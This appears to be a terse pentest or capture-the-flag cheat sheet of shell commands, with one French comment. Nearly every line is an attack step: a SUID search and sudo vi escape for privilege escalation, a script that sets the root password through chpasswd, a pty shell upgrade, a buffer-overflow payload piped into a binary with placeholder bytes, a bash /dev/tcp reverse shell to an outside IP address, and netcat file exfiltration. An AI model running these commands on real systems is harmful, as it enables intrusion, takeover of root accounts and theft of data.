steghide extract -sf image-name.jpg

--------------------------

find / -perm -u=s -type f 2>/dev/null -exec ls -l {} \; (Rechercher des fichiers commandes avec SUID disponible)
Find / -perm /u=s,g=s

--------------------------

python3 -c 'import pty; pty.spawn("/bin/sh")'

--------------------------

#!/bin/bash
echo root:Aa@1234567890 | /usr/sbin/chpasswd

--------------------------

sudo -l
sudo /usr/bin/vi -> :!bash

--------------------------

Wappalyzer/subfinder/aquatone/antigen

--------------------------

cat <(python -c 'print "A"*112+"/bin/sh\x00"+"\xzz\xzz\xzz"+"\x00"*5+"\xzz\xzz\xzz"+"\x00"*5+"C"*8+"D"*8+"\xzz\xzz\xzz"+"\x00"*5') - | ./myapp

Ropper/Ropper.py --file myapp | grep ""

gdb > disas all or disas main or disas xxxx

--------------------------

0<&121-;exec 121<>/dev/tcp/192.168.1.103/1111;sh <&121 >&121 2>&121>

--------------------------

nc -l -p 1234 > out.file

nc -w 3 [destination] 1234 < out.file